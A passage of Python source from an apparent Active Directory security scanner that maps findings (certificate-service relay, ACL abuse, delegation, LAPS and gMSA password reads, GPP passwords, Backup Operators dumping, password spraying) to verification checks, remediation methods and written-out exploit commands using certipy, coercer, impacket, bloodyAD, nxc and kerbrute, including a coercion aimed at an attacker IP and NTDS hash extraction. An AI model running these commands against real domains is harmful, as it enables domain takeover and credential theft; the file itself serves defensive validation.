                    "On the certificate authority's server, check whether web enrollment "
                    "is installed and served over plain HTTP. That endpoint accepts a "
                    "relayed authentication, whether NTLM or, where NTLM is disabled, "
                    "Kerberos.",
                    "Get-WindowsFeature ADCS-Web-Enrollment,ADCS-Enroll-Web-Svc\n"
                    "Get-WebBinding | Where-Object { $_.protocol -eq 'http' }",
                ),
                "disable_http_web_enrollment_entirely",
                fixed_when="Web enrollment is either removed from the CA host or no longer served over plain HTTP.",
            ),
            _for_methods(
                _ESC_FIND,
                "disable_http_web_enrollment_entirely",
                fixed_when="ADCS enumeration no longer reports a relayable web enrollment endpoint.",
            ),
        ),
        "gaps": (
            {
                "method": "harden_ca_web_enrollment",
                "kind": "verify",
                "reason": "No reliable external check confirms Extended Protection for Authentication on the enrollment endpoint, so verify it in IIS on the CA host.",
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Listen for an incoming authentication and relay it to the web "
                    "enrollment endpoint of {ca_name}, requesting a domain controller "
                    "certificate.",
                    "certipy relay -target http://<ca_host> -ca {ca_name} -template DomainController",
                ),
                "disable_http_web_enrollment_entirely",
            ),
            _for_methods(
                _xl(
                    "From another shell, make the domain controller authenticate to your "
                    "listener.",
                    "coercer coerce -u {executing_principal} -p '<password>' -d {domain} "
                    "-t {dc_fqdn} -l <attacker_ip>",
                ),
                "disable_http_web_enrollment_entirely",
            ),
            _for_methods(
                _xl(
                    "Authenticate with the relayed certificate as the domain controller's "
                    "machine account.",
                    "certipy auth -pfx <relayed_certificate>.pfx -dc-ip {dc_ip}",
                ),
                "disable_http_web_enrollment_entirely",
                fixed_when="Relayed authentication can no longer reach web enrollment to obtain a domain controller certificate.",
            ),
            _for_methods(
                _xl(
                    "Extended Protection blocks NTLM relay over that avenue, but the web enrollment endpoint remains active. Test whether a certificate can still be issued over the protected binding.",
                    "certipy relay -target https://<ca_host> -ca {ca_name} -template DomainController",
                ),
                "harden_ca_web_enrollment",
            ),
        ),
        "references": (_recipe("Unsigned endpoints", "ad/movement/adcs/unsigned-endpoints"),),
    },
    "adcsesc12": {
        "verify": (
            _vw(
                "On the CA host, read which key storage provider holds the key of "
                "{ca_name}. A provider named YubiHSM Key Storage Provider means the "
                "CA key lives in a YubiHSM2.",
                "certutil -getreg CA\\CSP\\Provider",
            ),
            _vw(
                "On the CA host, confirm the provider password is stored in the "
                "registry and see who can read it, without printing the password.",
                "(Get-Item 'HKLM:\\SOFTWARE\\Yubico\\YubiHSM').GetValueNames() "
                "-contains 'AuthKeysetPassword'\n"
                "(Get-Acl 'HKLM:\\SOFTWARE\\Yubico\\YubiHSM').Access | "
                "Select-Object IdentityReference,RegistryRights,AccessControlType",
            ),
            {
                **_vl(
                    "Read the key storage provider of {ca_name} remotely as an "
                    "administrator of the CA host. This reads configuration only.",
                    "reg.py -k -dc-ip {dc_ip} {domain}/{executing_principal}:'<password>'@<ca_host> "
                    "query -keyName 'HKLM\\SYSTEM\\CurrentControlSet\\Services\\CertSvc"
                    "\\Configuration\\{ca_name}\\CSP' -v Provider",
                ),
                # A remote registry read: only an account the scan PROVED is a
                # local administrator of the CA host is filled in.
                "requires": "local_admin",
            },
        ),
        "exploit": (
            _xw(
                "As an administrator of the CA host, read the stored HSM password.",
                "Get-ItemPropertyValue 'HKLM:\\SOFTWARE\\Yubico\\YubiHSM' "
                "-Name AuthKeysetPassword",
            ),
            _xw(
                "Import the CA certificate into your own certificate store and bind "
                "it to the key inside the HSM. The CA key then signs whatever "
                "certificate you ask it to, for any principal.",
                "certutil -addstore -user my <ca_certificate_file>\n"
                "certutil -csp \"YubiHSM Key Storage Provider\" -repairstore -user my \"{ca_name}\"",
            ),
        ),
        "references": (
            {
                "title": "ESC12: shell access to an AD CS CA with YubiHSM",
                "url": "https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm",
            },
            _recipe("Certificate authority", "ad/movement/adcs/certificate-authority"),
        ),
    },
    "genericall": {
        "verify": (
            _vw(
                "Read the ACL of {target} and keep the entries held by {source}. An "
                "Allow entry with GenericAll is the finding.",
                _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                "'*{source_identity}*' -and $_.ActiveDirectoryRights -match 'GenericAll' } | "
                "Select-Object IdentityReference,ActiveDirectoryRights,AccessControlType",
            ),
            _vl(
                "Read the same entries with the scan account. This is read-only.",
                _DACLREAD + " RIGHTS=FullControl",
            ),
        ),
        "exploit_builder": "acl_abuse",
        "references": (_recipe("DACL abuse", "ad/movement/dacl"),),
    },
    "genericwrite": {
        "verify": (
            _vw(
                "Read the ACL of {target} and keep the entries held by {source}. An "
                "Allow entry with GenericWrite, or WriteProperty over every attribute, "
                "is the finding.",
                _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                "'*{source_identity}*' -and $_.ActiveDirectoryRights -match "
                "'GenericWrite|WriteProperty' } | "
                "Select-Object IdentityReference,ActiveDirectoryRights,ObjectType,AccessControlType",
            ),
            _vl("Read the same entries with the scan account. This is read-only.", _DACLREAD),
        ),
        "exploit_builder": "acl_abuse",
        "references": (_recipe("DACL abuse", "ad/movement/dacl"),),
    },
    "writedacl": {
        "verify": (
            _vw(
                "Read the ACL of {target} and keep the entries held by {source}. An "
                "Allow entry with WriteDacl lets it grant itself any right.",
                _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                "'*{source_identity}*' -and $_.ActiveDirectoryRights -match 'WriteDacl' } | "
                "Select-Object IdentityReference,ActiveDirectoryRights,AccessControlType",
            ),
            _vl("Read the same entries with the scan account. This is read-only.", _DACLREAD),
        ),
        "exploit": (
            _xl(
                "Grant the principal you control full control over {target} by "
                "rewriting its ACL.",
                "impacket-dacledit " + _IMPACKET_K + " -action write -rights FullControl "
                "-principal {executing_principal} -target-dn '{target_dn}' "
                "'{domain}/{executing_principal}:<password>'",
            ),
        ),
        "exploit_builder": "acl_abuse",
        "references": (_recipe("Grant rights", "ad/movement/dacl/grant-rights"),),
    },
    "writeowner": {
        "verify": (
            _vw(
                "Read the owner of {target} and the entries {source} holds on it. An "
                "Allow entry with WriteOwner lets it take ownership, and an owner can "
                "rewrite the ACL.",
                "(Get-Acl \"{target_ad_path}\").Owner\n"
                + _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                "'*{source_identity}*' -and $_.ActiveDirectoryRights -match 'WriteOwner' } | "
                "Select-Object IdentityReference,ActiveDirectoryRights,AccessControlType",
            ),
            _vl("Read the same entries with the scan account. This is read-only.", _DACLREAD),
        ),
        "exploit": (
            _xl(
                "Make the principal you control the owner of {target}.",
                "impacket-owneredit " + _IMPACKET_K + " -action write "
                "-new-owner {executing_principal} -target-dn '{target_dn}' "
                "'{domain}/{executing_principal}:<password>'",
            ),
            _xl(
                "As the owner, grant it full control over {target}.",
                "impacket-dacledit " + _IMPACKET_K + " -action write -rights FullControl "
                "-principal {executing_principal} -target-dn '{target_dn}' "
                "'{domain}/{executing_principal}:<password>'",
            ),
        ),
        "exploit_builder": "acl_abuse",
        "references": (_recipe("Grant ownership", "ad/movement/dacl/grant-ownership"),),
    },
    "forcechangepassword": {
        "verify": (
            _vw(
                "Read the ACL of {target} and keep the User-Force-Change-Password "
                "entries. An Allow entry for {source} means it can set a new password "
                "without knowing the current one. This check changes nothing.",
                _ACL_OF_TARGET + " | Where-Object { $_.ObjectType -eq "
                "'00299570-246d-11d0-a768-00aa006e0529' -and $_.IdentityReference -like "
                "'*{source_identity}*' } | Select-Object IdentityReference,ObjectType,AccessControlType",
            ),
            _vl(
                "Read the same entry with the scan account. This is read-only.",
                _DACLREAD + " RIGHTS=ResetPassword",
            ),
        ),
        "exploit": (
            _xl(
                "Set a new password on {target}. This changes the account's real "
                "password, so agree it with the account owner first.",
                _BLOODYAD_AS_EXECUTOR + " set password {target_identity} '<new_password>'",
            ),
            _xl(
                "The same reset over SAMR.",
                "nxc smb {dc_ip} -u {executing_principal} -p '<password>' -M change-password "
                "-o USER={target_identity} NEWPASS='<new_password>'",
            ),
        ),
        "references": (
            _recipe("ForceChangePassword", "ad/movement/dacl/forcechangepassword"),
        ),
    },
    "addmember": {
        "verify": (
            _vw(
                "Read the ACL of {target} and keep the entries that grant write access "
                "to its member attribute. An Allow entry for {source} means it can add "
                "anyone to the group.",
                _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                "'*{source_identity}*' -and ($_.ObjectType -eq "
                "'bf9679c0-0de6-11d0-a285-00aa003049e2' -or $_.ActiveDirectoryRights -match "
                "'GenericAll|GenericWrite') } | "
                "Select-Object IdentityReference,ActiveDirectoryRights,ObjectType,AccessControlType",
            ),
            _vl(
                "Read the same entries with the scan account. This is read-only.",
                _DACLREAD + " RIGHTS=WriteMembers",
            ),
        ),
        "exploit": (
            _xl(
                "Add the principal you control to {target}, then request a new ticket "
                "so the membership is part of it.",
                _BLOODYAD_AS_EXECUTOR + " add groupMember {target_identity} {executing_principal}",
            ),
        ),
        "references": (_recipe("AddMember", "ad/movement/dacl/addmember"),),
    },
    "addself": {
        "verify": (
            _vw(
                "Read the ACL of {target} and keep the validated-write entries on its "
                "member attribute. An Allow entry for {source} means it can add itself "
                "to the group.",
                _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                "'*{source_identity}*' -and $_.ActiveDirectoryRights -match 'Self' } | "
                "Select-Object IdentityReference,ActiveDirectoryRights,ObjectType,AccessControlType",
            ),
            _vl("Read the same entries with the scan account. This is read-only.", _DACLREAD),
        ),
        "exploit": (
            _xl(
                "Add {source} to {target}, then request a new ticket so the membership "
                "is part of it.",
                _BLOODYAD_AS_EXECUTOR + " add groupMember {target_identity} {executing_principal}",
            ),
        ),
        "references": (_recipe("AddMember", "ad/movement/dacl/addmember"),),
    },
    "readlapspassword": {
        "verify": (
            _for_methods(
                _vw(
                    "Confirm {target} has a LAPS-managed password and list the entries "
                    "{source} holds on the computer object. Read access to the password "
                    "attribute, or an extended right covering it, is the finding.",
                    "Get-ADComputer -Identity {target_identity} -Properties "
                    "ms-Mcs-AdmPwdExpirationTime,msLAPS-PasswordExpirationTime | "
                    "Select-Object Name,ms-Mcs-AdmPwdExpirationTime,msLAPS-PasswordExpirationTime\n"
                    + _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                    "'*{source_identity}*' -and $_.ActiveDirectoryRights -match "
                    "'ReadProperty|ExtendedRight|GenericAll' } | "
                    "Select-Object IdentityReference,ActiveDirectoryRights,ObjectType",
                ),
                "restrict_laps_read",
                fixed_when=writer_pending("laps_readable.verify.windows.read_acl.fixed_when"),
            ),
            _for_methods(
                _vl("Read the same entries with the scan account. This is read-only.", _DACLREAD),
                "restrict_laps_read",
                fixed_when=writer_pending("laps_readable.verify.linux.daclread.fixed_when"),
            ),
        ),
        "gaps": (
            {
                "method": "tighten_ou_restructuring_auditing_delegation",
                "kind": "verify",
                "reason": writer_pending("laps_readable.gap.verify.tighten_ou_restructuring_auditing_delegation.reason"),
            },
            {
                "method": "tighten_ou_restructuring_auditing_delegation",
                "kind": "exploit",
                "reason": writer_pending("laps_readable.gap.exploit.tighten_ou_restructuring_auditing_delegation.reason"),
            },
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Read the local administrator password of {target} as {source}.",
                    _BLOODYAD_AS_EXECUTOR + " get object {target_identity} "
                    "--attr ms-Mcs-AdmPwd,msLAPS-Password",
                ),
                "restrict_laps_read",
            ),
            _for_methods(
                _xl(
                    "The same read for every computer the principal can see.",
                    "nxc ldap {dc_ip} -u {executing_principal} -p '<password>' -M laps",
                ),
                "restrict_laps_read",
                fixed_when=writer_pending("laps_readable.exploit.linux.read.fixed_when"),
            ),
        ),
        "references": (_recipe("ReadLAPSPassword", "ad/movement/dacl/readlapspassword"),),
    },
    "readgmsapassword": {
        "verify": (
            _for_methods(
                _vw(
                    "List the principals allowed to retrieve the managed password of "
                    "{target}. {source} appearing here, directly or through a group, is "
                    "the finding.",
                    "Get-ADServiceAccount -Identity {target_identity} -Properties "
                    "PrincipalsAllowedToRetrieveManagedPassword | "
                    "Select-Object Name,PrincipalsAllowedToRetrieveManagedPassword",
                ),
                "restrict_managed_password_readers",
                "replace_gmsa_re_scope_membership",
                fixed_when="PrincipalsAllowedToRetrieveManagedPassword on the gMSA lists only the service hosts that run it.",
            ),
            _for_methods(
                _vl(
                    "Read the same list with the scan account. This is read-only and "
                    "returns no password.",
                    "bloodyAD -k --host {dc_fqdn} --dc-ip {dc_ip} -d {domain} -u {auth_user} "
                    "-p '<password>' get object {target_identity} "
                    "--attr msDS-GroupMSAMembership --resolve-sd",
                ),
                "restrict_managed_password_readers",
                "replace_gmsa_re_scope_membership",
                fixed_when="The msDS-GroupMSAMembership attribute no longer resolves to this principal.",
            ),
        ),
        "exploit": (
            _for_methods(
                _xl(
                    "Retrieve the managed password of {target} as {source}. The tool "
                    "derives its NT hash.",
                    _BLOODYAD_AS_EXECUTOR + " get object {target_identity} --attr msDS-ManagedPassword",
                ),
                "restrict_managed_password_readers",
                "replace_gmsa_re_scope_membership",
            ),
            _for_methods(
                _xl(
                    "The same retrieval for every managed account the principal can read.",
                    "nxc ldap {dc_ip} -u {executing_principal} -p '<password>' --gmsa",
                ),
                "restrict_managed_password_readers",
                "replace_gmsa_re_scope_membership",
                fixed_when="This principal can no longer retrieve the gMSA managed password.",
            ),
        ),
        "references": (_recipe("ReadGMSAPassword", "ad/movement/dacl/readgmsapassword"),),
    },
    "allowedtodelegate": {
        "verify": (
            _vw(
                "List the services {source} may delegate to. A value in "
                "msDS-AllowedToDelegateTo naming {target} is the finding, and the "
                "0x1000000 bit in userAccountControl (protocol transition) lets it "
                "impersonate any user without that user's ticket.",
                "Get-ADObject -LDAPFilter '(sAMAccountName={source_identity})' -Properties "
                "msDS-AllowedToDelegateTo,userAccountControl | "
                "Select-Object Name,msDS-AllowedToDelegateTo,userAccountControl",
            ),
            _vl(
                "List every delegation in the domain with the scan account. This is "
                "read-only.",
                "impacket-findDelegation " + _IMPACKET_K + " '{domain}/{auth_user}:<password>'",
            ),
        ),
        "exploit": (
            _xl(
                "With protocol transition (the TrustedToAuthForDelegation flag), request "
                "a service ticket to {target} as {impersonated_user} directly. Use one of "
                "the services listed in msDS-AllowedToDelegateTo; the file-sharing service "
                "is shown.",
                "impacket-getST -k -dc-ip {dc_ip} -spn cifs/{target_hostname} "
                "-impersonate {impersonated_user} '{domain}/{executing_principal}:<password>'",
            ),
            _xl(
                "Use the ticket the previous command saved to open the host's file "
                "shares as {impersonated_user}.",
                "KRB5CCNAME=<saved_ticket>.ccache impacket-smbclient -k -no-pass "
                "{target_hostname}",
            ),
            _xl(
                "Without protocol transition (Kerberos only), the direct chain is refused, "
                "so first get a computer account you control (machine-account quota).",
                "impacket-addcomputer -dc-ip {dc_ip} -computer-name '<new_computer>$' "
                "-computer-pass '<new_password>' '{domain}/{executing_principal}:<password>'",
            ),
            _xl(
                "Grant that account resource-based delegation on the delegating account "
                "itself, writing its msDS-AllowedToActOnBehalfOfOtherIdentity.",
                "impacket-rbcd -dc-ip {dc_ip} -delegate-to '{source_identity}' "
                "-delegate-from '<new_computer>$' -action write '{domain}/{executing_principal}:<password>'",
            ),
            _xl(
                "In the first hop, as that account, obtain a forwardable ticket of "
                "{impersonated_user} to the delegating account's own service.",
                "impacket-getST -dc-ip {dc_ip} -spn 'cifs/{source_hostname}' "
                "-impersonate '{impersonated_user}' '{domain}/<new_computer>$:<new_password>'",
            ),
            _xl(
                "In the second hop, as the delegating account, use that forwardable ticket "
                "as the additional ticket to reach the delegated service on {target_hostname}.",
                "impacket-getST -dc-ip {dc_ip} -spn 'cifs/{target_hostname}' "
                "-impersonate '{impersonated_user}' "
                "-additional-ticket '<forwardable_ticket>.ccache' "
                "'{domain}/{source_identity}:<password>'",
            ),
        ),
        "references": (
            _recipe("Constrained delegation", "ad/movement/kerberos/delegations/constrained"),
        ),
    },
    "allowedtoact": {
        "verify": (
            _vw(
                "Read the resource-based delegation list of {target}. An entry for "
                "{source} lets it impersonate any user to the host.",
                "Get-ADComputer -Identity {target_identity} -Properties "
                "PrincipalsAllowedToDelegateToAccount | "
                "Select-Object Name,PrincipalsAllowedToDelegateToAccount",
            ),
            _vl(
                "Read the same list with the scan account. This is read-only.",
                "impacket-rbcd " + _IMPACKET_K + " -delegate-to {target_identity} "
                "-action read '{domain}/{auth_user}:<password>'",
            ),
        ),
        "exploit": (
            _xl(
                "Request a service ticket to {target} as {impersonated_user} through "
                "the delegation {source} holds.",
                "impacket-getST -k -dc-ip {dc_ip} -spn cifs/{target_hostname} "
                "-impersonate {impersonated_user} '{domain}/{executing_principal}:<password>'",
            ),
            _xl(
                "Use the ticket the previous command saved to open the host's file "
                "shares as {impersonated_user}.",
                "KRB5CCNAME=<saved_ticket>.ccache impacket-smbclient -k -no-pass "
                "{target_hostname}",
            ),
        ),
        "references": (
            _recipe("Resource-based constrained delegation", "ad/movement/kerberos/delegations/rbcd"),
        ),
    },
    "unconstraineddelegation": {
        "verify": (
            _for_methods(
                _vw(
                    "List the computers trusted for unconstrained delegation, other than "
                    "the domain controllers. Every account that authenticates to one of "
                    "them leaves a reusable ticket in its memory.",
                    "Get-ADComputer -LDAPFilter "
                    "'(&(userAccountControl:1.2.840.113556.1.4.803:=524288)"
                    "(!(primaryGroupID=516)))' -Properties TrustedForDelegation | "
                    "Select-Object Name,TrustedForDelegation",
                ),
                "disable_unconstrained_delegation",
                fixed_when="No account other than the domain controllers is trusted for unconstrained delegation.",
            ),
            _vw(
                "List the privileged accounts that are not protected from delegation. "
                "Members of Protected Users, or accounts marked as sensitive, never "
                "leave such a ticket.",
                "Get-ADUser -LDAPFilter '(adminCount=1)' -Properties AccountNotDelegated | "
                "Where-Object { -not $_.AccountNotDelegated } | Select-Object SamAccountName",
            ),
            _for_methods(
                _vl(
                    "List the same computers with the scan account. This is read-only.",
                    "nxc ldap {dc_ip} -u {auth_user} -p '<password>' --trusted-for-delegation",
                ),
                "disable_unconstrained_delegation",
                fixed_when="Enumeration no longer lists the account as trusted for unconstrained delegation.",
            ),
        ),
        "gaps": (
        ),
        "exploit": (
            _for_methods(
                _xw(
                    "On {source}, with local administrator rights, watch for tickets "
                    "arriving in memory.",
                    "Rubeus.exe monitor /interval:5 /nowrap",
                ),
                "disable_unconstrained_delegation",
            ),
            _for_methods(
                _xl(
                    "Make the domain controller authenticate to {source}, which leaves its "
                    "ticket there for the monitor to capture.",
                    "coercer coerce -u {executing_principal} -p '<password>' -d {domain} "
                    "-t {dc_fqdn} -l {source_hostname}",
                ),
                "disable_unconstrained_delegation",
                fixed_when="Coercing a domain controller no longer leaves a reusable ticket on the host.",
            ),
            _for_methods(
                _xl(
                    "Protected Users, sensitive account marking, and monitoring leave the unconstrained delegation flag active during migration, so tickets from unprotected accounts can still be captured.",
                    "coercer coerce -u {executing_principal} -p '<password>' -d {domain} -t {dc_fqdn} -l {source_hostname}",
                ),
                "contain_blast_radius_migration_progress",
            ),
        ),
        "references": (
            _recipe("Unconstrained delegation", "ad/movement/kerberos/delegations/unconstrained"),
        ),
    },
    "addkeycredentiallink": {
        "verify": (
            _vw(
                "Read the ACL of {target} and keep the write entries {source} holds. "
                "Write access to msDS-KeyCredentialLink, or full control, lets it add "
                "a key it owns and log on as the account.",
                _ACL_OF_TARGET + " | Where-Object { $_.IdentityReference -like "
                "'*{source_identity}*' -and ($_.ObjectType -eq "
                "'5b47d60f-6090-40b2-9f37-2a4de88f3063' -or $_.ActiveDirectoryRights -match "
                "'GenericAll|GenericWrite') } | "
                "Select-Object IdentityReference,ActiveDirectoryRights,ObjectType,AccessControlType",
            ),
            _vl("Read the same entries with the scan account. This is read-only.", _DACLREAD),
        ),
        "exploit": (
            _xl(
                "Add a key credential to {target}, authenticate as it with PKINIT and "
                "recover its NT hash. The tool removes the key it added afterwards.",
                "certipy shadow auto -k -dc-host {dc_fqdn} -dc-ip {dc_ip} "
                "-u {executing_principal}@{domain} -p '<password>' -account {target_identity}",
            ),
        ),
        "references": (_recipe("Shadow Credentials", "ad/movement/kerberos/shadow-credentials"),),
    },
    "hasshadowcredentials": {
        "verify": (
            _vw(
                "Read the key credentials stored on {target}. An entry that no Windows "
                "Hello or device registration accounts for is a key someone else can "
                "log on with.",
                "Get-ADObject -LDAPFilter '(sAMAccountName={target_identity})' -Properties "
                "msDS-KeyCredentialLink | Select-Object DistinguishedName,msDS-KeyCredentialLink",
            ),
            _vw(
                "List every object in the domain that carries a key credential.",
                "Get-ADObject -LDAPFilter '(msDS-KeyCredentialLink=*)' | "
                "Select-Object DistinguishedName,ObjectClass",
            ),
            _vl(
                "List the key credentials on {target} with the scan account. This is "
                "read-only.",
                "certipy shadow list -k -dc-host {dc_fqdn} -dc-ip {dc_ip} "
                "-u {auth_user}@{domain} -p '<password>' -account {target_identity}",
            ),
        ),
        "exploit": (
            _xl(
                "Whoever holds the private key of a stored credential logs on as "
                "{target} with PKINIT and recovers its NT hash.",
                "certipy auth -pfx <key_credential_certificate>.pfx -dc-ip {dc_ip} "
                "-username {target_identity} -domain {domain}",
            ),
        ),
        "references": (_recipe("Shadow Credentials", "ad/movement/kerberos/shadow-credentials"),),
    },
    "gpppassword": {
        "verify": (
            _vw(
                (
                    "Enumerate SYSVOL for leftover GPP files carrying a cpassword attribute: any "
                    "match means a credential is still exposed."
                ),
                (
                    "Get-ChildItem \\\\{domain}\\SYSVOL -Recurse -Include "
                    "Groups.xml,Services.xml,ScheduledTasks.xml,DataSources.xml,Printers.xml,Drives.xml "
                    "-ErrorAction SilentlyContinue | Select-String cpassword"
                ),
            ),
            _vw(
                "Confirm MS14-025 is applied so no NEW GPP password can be created.",
                "Get-HotFix -Id KB2962486 -ErrorAction SilentlyContinue",
            ),
            _vl(
                (
                    "Read-only SYSVOL scan for GPP files carrying a cpassword attribute, no "
                    "decryption performed."
                ),
                "nxc smb {dc_ip} -u <user> -p <password> -M gpp_password",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Find and pull GPP XML files from SYSVOL (normally requires an authenticated "
                    "domain user; an unauthenticated null/guest SMB session can expose it too)"
                ),
                "nxc smb {dc_ip} -u <user> -p <password> -M gpp_password",
            ),
            _xl(
                (
                    "To do it by hand, browse the policy folders under \\\\{domain}\\SYSVOL\\{domain}\\Policies "
                    "for Groups.xml, Services.xml, ScheduledTasks.xml, DataSources.xml, Printers.xml "
                    "and Drives.xml, read the cpassword attribute, then decrypt it with the published "
                    "GPP AES key."
                ),
                "gpp-decrypt <cpassword_blob>",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Group Policy Preferences",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/group-policy-preferences",
            },
        ),
    },
    "passwordinshare": {
        "verify": (
            _vw(
                (
                    "List who currently holds read on the share and on the underlying folder, and "
                    "confirm the credential-less grantees ADscan reported are gone."
                ),
                (
                    "Get-SmbShareAccess -Name <ShareName>\n"
                    "Get-Acl \"<SharePath>\" | Format-List"
                ),
            ),
            _vw(
                "Confirm the null-session policy is hardened.",
                (
                    "Get-ItemProperty -Path "
                    "'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\LanmanServer\\Parameters' -Name "
                    "RestrictNullSessAccess,NullSessionShares"
                ),
            ),
            _vl(
                (
                    "Read-only confirmation that the file is no longer reachable with no "
                    "credential."
                ),
                "smbclient -N //{dc_ip}/<share> -c 'get <path>'",
            ),
        ),
        "exploit": (
            _xl(
                "Hunt shares for files that look like they carry credentials.",
                (
                    "nxc smb {dc_ip} -u <user> -p <password> -M spider_plus --pattern "
                    "'*pass*,*cred*,*.kdbx,*.config,*.xml'"
                ),
            ),
            _xl(
                "Where an unauthenticated null or guest session is allowed, list the share without credentials.",
                "smbclient -N //{dc_ip}/<share>",
            ),
            _xl(
                "Read a matching file directly once it is located.",
                "smbclient //{dc_ip}/<share> -c 'get <path>'",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Dumping",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping",
            },
        ),
    },
    "backupoperatorescalation": {
        "verify": (
            _vw(
                (
                    "List who holds Backup Operators (recurse to catch nested groups) and confirm "
                    "the principal actually carries SeBackupPrivilege on a DC."
                ),
                (
                    "Get-ADGroupMember -Identity 'Backup Operators' -Recursive |\n"
                    "  Select-Object name, objectClass, distinguishedName"
                ),
            ),
            _vw(
                "On the domain controller, check the effective privilege token.",
                "whoami /priv | findstr SeBackupPrivilege",
            ),
            _vw(
                "Inspect the group object directly if needed.",
                "Get-ADGroup -Identity 'Backup Operators' -Properties Members",
            ),
            _vl(
                (
                    "Read-only enumeration of Backup Operators membership over LDAP, no privilege "
                    "exercised."
                ),
                "nxc ldap {dc_ip} -u <user> -p <password> --groups 'Backup Operators'",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Route 1 - remote registry hive dump (recover local SAM + LSA secrets, incl. "
                    "the DC machine-account key)"
                ),
                "nxc smb {dc_ip} -u <user> -p <password> --sam --lsa",
            ),
            _xl(
                "The same remote dump, authenticating with Kerberos only.",
                "impacket-secretsdump -k -no-pass {domain}/<user>@{dc_fqdn}",
            ),
            _xw(
                (
                    "Route 2 reads ntds.dit through a shadow copy. On the DC, SeBackupPrivilege lets "
                    "the account copy files past their ACL. The diskshadow script file creates a "
                    "shadow copy of the system volume and exposes it as a drive letter."
                ),
                (
                    "diskshadow /s shadow.txt\n"
                    "robocopy <shadow_drive>:\\Windows\\NTDS . ntds.dit /b\n"
                    "reg save HKLM\\SYSTEM SYSTEM"
                ),
            ),
            _xl(
                "Extract every domain hash offline from the copied files.",
                "impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: NTDS",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/dumping/ntds",
            },
        ),
    },
    "passwordspray": {
        "verify": (
            _vw(
                (
                    "Read the lockout policy so you know the spray window the attacker must stay "
                    "under."
                ),
                (
                    "Get-ADDefaultDomainPasswordPolicy | Select-Object LockoutThreshold, "
                    "LockoutObservationWindow, LockoutDuration"
                ),
            ),
            _vw(
                "Check for fine-grained password policies that override the default.",
                "Get-ADFineGrainedPasswordPolicy -Filter *",
            ),
            _vw(
                (
                    "Review failed-logon events for the spray signature (many distinct accounts, "
                    "one source, one password, short window)"
                ),
                (
                    "Get-WinEvent -FilterHashtable @{LogName='Security';Id=4625} -MaxEvents 200 |\n"
                    "  Select-Object TimeCreated, @{n='Account';e={$_.Properties[5].Value}}, "
                    "@{n='Source';e={$_.Properties[19].Value}}"
                ),
            ),
            _vl(
                (
                    "Read-only: pull the domain password and lockout policy so you know the safe "
                    "spray window before testing anything."
                ),
                "nxc smb {dc_ip} -u <user> -p <password> --pass-pol",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Spray ONE password across a username list. Space the rounds under the domain "
                    "lockout threshold/observation window so no account locks. Kerberos pre-auth "
                    "spray (quieter, AES-friendly, only an AS-REQ per user)"
                ),
                "kerbrute passwordspray -d {domain} --dc {dc_ip} users.txt 'Season2024!'",
            ),
            _xl(
                "(or over SMB, continuing past the first hit)",
                "nxc smb {dc_ip} -u users.txt -p 'Season2024!' --continue-on-success",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Spraying",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/spraying",
            },
        ),
    },
    "useraspass": {
        "verify": (
            _vw(
                "Read the lockout policy so you know the window a spray must stay under.",
                (
                    "Get-ADDefaultDomainPasswordPolicy | Select-Object LockoutThreshold, "
                    "LockoutObservationWindow, LockoutDuration"
                ),
            ),
            _vw(
                (
                    "Surface the likely stale/service accounts this pattern tends to hide on, for "
                    "a targeted credential audit."
                ),
                (
                    "Get-ADUser -Filter {Enabled -eq $true} -Properties PasswordLastSet, "
                    "ServicePrincipalName |\n"
                    "  Select-Object SamAccountName, PasswordLastSet, ServicePrincipalName"
                ),
            ),
            _vw(
                (
                    "Review failed-logon events for the spray signature (many distinct accounts, "
                    "one source, one observation window)"
                ),
                "Get-WinEvent -FilterHashtable @{LogName='Security';Id=4625} -MaxEvents 200",
            ),
            _vl(
                (
                    "Read-only confirmation that each account's name is NOT accepted as its "
                    "password (--no-bruteforce tests user == pass only)"
                ),
                "nxc smb {dc_ip} -u users.txt -p users.txt --no-bruteforce",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Try each account's own name as its password (user == pass) across the whole "
                    "user list. --no-bruteforce pairs line N of -u with line N of -p, so each "
                    "account is tested only with its own name (one attempt per account). Space the "
                    "rounds under the domain lockout threshold/observation window so no account "
                    "locks."
                ),
                (
                    "nxc smb {dc_ip} -u users.txt -p users.txt --no-bruteforce "
                    "--continue-on-success"
                ),
            ),
            _xl(
                "(quieter Kerberos pre-auth variant, only an AS-REQ per user)",
                "kerbrute bruteuser -d {domain} --dc {dc_ip} --user-as-pass users.txt",
            ),
        ),
        "references": (
            {
                "title": "The Hacker Recipes: Spraying",
                "url": "https://www.thehacker.recipes/ad/movement/credentials/spraying",
            },
        ),
    },
    "userdescription": {
        "verify": (
            _vw(
                (
                    "Enumerate accounts carrying a description or info value and review each for "
                    "anything password-shaped."
                ),
                (
                    "Get-ADUser -Filter {Description -like \"*\"} -Properties Description, info |\n"
                    "  Select-Object SamAccountName, Description, info"
                ),
            ),
            _vl(
                (
                    "Read-only read of the description/info attributes, no authentication attempt "
                    "made against recovered values."
                ),
                "nxc ldap {dc_ip} -u <user> -p <password> -M user-desc",
            ),
        ),
        "exploit": (
            _xl(
                (
                    "Read the description/info attribute of every account over LDAP and look for "
                    "anything password-shaped."
                ),
                "nxc ldap {dc_ip} -u <user> -p <password> -M user-desc",
            ),
            _xl(
                "(or a raw LDAP read of the same attributes)",
                (
